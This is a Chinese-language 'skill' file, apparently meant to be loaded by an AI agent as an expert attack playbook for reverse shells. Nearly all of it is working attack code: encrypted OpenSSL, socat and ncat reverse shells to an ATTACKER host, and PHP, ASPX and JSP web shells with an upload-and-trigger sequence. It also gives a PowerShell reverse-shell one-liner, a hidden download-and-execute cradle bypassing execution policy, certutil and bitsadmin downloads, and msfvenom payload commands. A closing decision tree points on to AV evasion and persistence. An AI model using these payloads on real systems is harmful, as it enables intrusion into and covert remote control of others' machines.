---
name: reverse-shell-techniques
description: >-
  反弹 shell——建立远程 shell 含各语言 one-liner 时用。
category: tradecraft
layer: technique
tags: [technique, tradecraft, reverse, shell]
---

# 技能：反弹 Shell 技术 —— 专家攻击剧本

> **加载判据**：反弹 Shell 专家技术。

## 1. 反弹 Shell 与绑定 Shell 的选择

| 因素 | 反弹 Shell | 绑定 Shell |
|---|---|---|
| 防火墙（出站） | 出站允许时可用 | 被出口过滤阻断 |
| 防火墙（入站） | 不被阻断 | 需要对受害者有入站访问 |
| NAT | 可用（受害者主动连出） | 失败（无法触达 NAT 后面的受害者） |
| 检测 | 出站连接 —— 可疑度较低 | 监听端口 —— 容易被检测 |
| 默认选择 | **几乎总是首选** | 仅在无出站且有入站时使用 |
## 2. 加密 Shell

### OpenSSL 反弹 Shell

```bash
# 攻击者：生成证书 + 监听
openssl req -x509 -newkey rsa:4096 -keyout key.pem -out cert.pem -days 365 -nodes -subj '/CN=localhost'
openssl s_server -quiet -key key.pem -cert cert.pem -port 4444

# 受害者：
mkfifo /tmp/s; /bin/sh -i < /tmp/s 2>&1 | openssl s_client -quiet -connect ATTACKER:4444 > /tmp/s; rm /tmp/s
```

### Socat 加密 Shell

```bash
# 攻击者：生成证书 + 监听
openssl req -newkey rsa:2048 -nodes -keyout shell.key -x509 -days 30 -out shell.crt
cat shell.key shell.crt > shell.pem
socat OPENSSL-LISTEN:4444,cert=shell.pem,verify=0,fork STDOUT

# 受害者：
socat OPENSSL:ATTACKER:4444,verify=0 EXEC:/bin/bash,pty,stderr,setsid,sigint,sane
```

### Ncat SSL

```bash
# 攻击者：
ncat --ssl -lvnp 4444

# 受害者：
ncat --ssl ATTACKER 4444 -e /bin/bash
```## 3. Web Shell

### PHP

```php
<?php system($_GET['cmd']); ?>
<?php echo shell_exec($_GET['cmd']); ?>
<?php passthru($_REQUEST['cmd']); ?>

<!-- 最小化隐蔽 shell -->
<?=`$_GET[0]`?>

<!-- 基于 POST 带密码 -->
<?php if($_POST['k']==='SECRET'){system($_POST['cmd']);} ?>
```

### ASPX

```aspx
<%@ Page Language="C#" %>
<%@ Import Namespace="System.Diagnostics" %>
<% Process.Start(new ProcessStartInfo("cmd.exe","/c "+Request["cmd"]){UseShellExecute=false,RedirectStandardOutput=true}).StandardOutput.ReadToEnd(); %>
```

### JSP

```jsp
<%@ page import="java.io.*" %>
<% Process p=Runtime.getRuntime().exec(request.getParameter("cmd"));
BufferedReader br=new BufferedReader(new InputStreamReader(p.getInputStream()));
String l;while((l=br.readLine())!=null){out.println(l);} %>
```

### 上传 + 触发模式

```
1. 找到上传端点 → 用允许的扩展名绕过上传 shell
2. 定位上传的文件（可预测路径、目录列表、响应泄露）
3. 触发：GET /uploads/shell.php?cmd=id
4. 升级为反弹 shell：?cmd=bash -c 'bash -i >& /dev/tcp/ATTACKER/4444 0>&1'
```## 4. PTY 升级序列

### 标准 Python 升级

```bash
# 步骤 1：生成 PTY
python3 -c 'import pty;pty.spawn("/bin/bash")'

# 步骤 2：将 shell 置于后台
# 按 Ctrl+Z

# 步骤 3：配置终端（在攻击者端）
stty raw -echo; fg

# 步骤 4：设置环境（回到 shell 中）
export TERM=xterm-256color
stty rows 40 cols 160
```

### 替代升级方法

```bash
# script 命令
script /dev/null -c bash

# socat 完整 PTY（需要受害者端有 socat）
# 攻击者：
socat file:`tty`,raw,echo=0 tcp-listen:4444
# 受害者：
socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:ATTACKER:4444

# rlwrap 提供 readline 支持（攻击者端）
rlwrap nc -lvnp 4444

# expect
/usr/bin/expect -c 'spawn bash; interact'
```## 5. 文件传输方法

### Linux

```bash
# wget / curl
wget http://ATTACKER:8000/file -O /tmp/file
curl http://ATTACKER:8000/file -o /tmp/file

# Python HTTP 服务器（攻击者端）
python3 -m http.server 8000

# nc 文件传输
# 接收端：
nc -lvnp 9999 > file
# 发送端：
nc RECEIVER 9999 < file

# base64 编码/解码（无需工具）
# 在源端编码：
base64 -w0 file
# 在目标端粘贴：
echo "BASE64_STRING" | base64 -d > file

# 通过跳板使用 scp
scp -o ProxyJump=pivot user@target:/path/file ./local
```

### Windows

```powershell
# PowerShell DownloadFile
(New-Object Net.WebClient).DownloadFile('http://ATTACKER/file','C:\temp\file')

# PowerShell Invoke-WebRequest（PS 3.0+）
Invoke-WebRequest -Uri http://ATTACKER/file -OutFile C:\temp\file
iwr http://ATTACKER/file -o C:\temp\file

# certutil
certutil -urlcache -f http://ATTACKER/file C:\temp\file

# bitsadmin
bitsadmin /transfer job /download /priority high http://ATTACKER/file C:\temp\file

# SMB 共享（攻击者托管）
# 攻击者：impacket-smbserver share /tmp/share -smb2support
copy \\ATTACKER\share\file C:\temp\file
```## 6. PowerShell 反弹 Shell

```powershell
# 单行 TCP 反弹 shell
$c=New-Object Net.Sockets.TCPClient('ATTACKER',4444);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$r2=$r+'PS '+(pwd).Path+'> ';$sb=([Text.Encoding]::ASCII).GetBytes($r2);$s.Write($sb,0,$sb.Length);$s.Flush()};$c.Close()

# 下载 cradle + 执行
powershell -nop -w hidden -ep bypass -c "IEX(New-Object Net.WebClient).DownloadString('http://ATTACKER/shell.ps1')"

# Base64 编码执行
$cmd = '...reverse shell code...'
$bytes = [Text.Encoding]::Unicode.GetBytes($cmd)
$encoded = [Convert]::ToBase64String($bytes)
powershell -ep bypass -enc $encoded
```## 7. MSFVENOM Payload

```bash
# Linux 反弹 shell（ELF）
msfvenom -p linux/x64/shell_reverse_tcp LHOST=ATTACKER LPORT=4444 -f elf -o shell

# Windows 反弹 shell（EXE）
msfvenom -p windows/x64/shell_reverse_tcp LHOST=ATTACKER LPORT=4444 -f exe -o shell.exe

# Meterpreter（分阶段）
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=ATTACKER LPORT=4444 -f exe -o meter.exe

# Web payload
msfvenom -p php/reverse_php LHOST=ATTACKER LPORT=4444 -f raw > shell.php
msfvenom -p java/jsp_shell_reverse_tcp LHOST=ATTACKER LPORT=4444 -f raw > shell.jsp
msfvenom -p windows/x64/shell_reverse_tcp LHOST=ATTACKER LPORT=4444 -f aspx -o shell.aspx

# DLL / HTA / VBS
msfvenom -p windows/x64/shell_reverse_tcp LHOST=ATTACKER LPORT=4444 -f dll -o evil.dll
msfvenom -p windows/shell_reverse_tcp LHOST=ATTACKER LPORT=4444 -f hta-psh -o evil.hta
msfvenom -p windows/shell_reverse_tcp LHOST=ATTACKER LPORT=4444 -f vbs -o evil.vbs
```## 8. 决策树

```
需要在目标上获得远程 shell
│
├── 已能执行命令（RCE）？
│   ├── Linux 目标？
│   │   ├── 有 bash/python/perl？ → 单行反弹 shell（CHEATSHEET.md）
│   │   ├── 需要加密？ → OpenSSL 或 socat SSL shell（§2）
│   │   └── 出站被阻断？ → 绑定 shell 或隧道（见 tunneling-and-pivoting）
│   │
│   ├── Windows 目标？
│   │   ├── 有 PowerShell？ → PS 反弹 shell（§6）
│   │   ├── 需要二进制？ → msfvenom payload（§7）
│   │   └── AV 阻断？ → 加载 windows-av-evasion 技能
│   │
│   └── Web 服务器（可上传）？
│       ├── PHP？ → PHP web shell（§3） → 升级为反弹 shell
│       ├── ASP.NET？ → ASPX shell（§3）
│       └── Java/Tomcat？ → JSP shell（§3）
│
├── 拿到的是哑 shell？
│   ├── 有 Python？ → PTY 升级（§4）
│   ├── 有 script？ → script /dev/null -c bash（§4）
│   ├── 目标上有 socat？ → socat 完整 PTY（§4）
│   └── 都没有？ → 在攻击者端用 rlwrap 提供 readline
│
├── 需要传输工具？
│   ├── Linux：wget/curl/nc/base64（§5）
│   ├── Windows：certutil/PowerShell/bitsadmin/SMB（§5）
│   └── 无出站？ → base64 复制粘贴（§5）
│
└── Shell 已建立 —— 下一步？
    ├── 提权 → 加载 linux/windows-privilege-escalation
    ├── 跳板进入内网 → 加载 tunneling-and-pivoting
    └── 持久化 → 植入后门
```
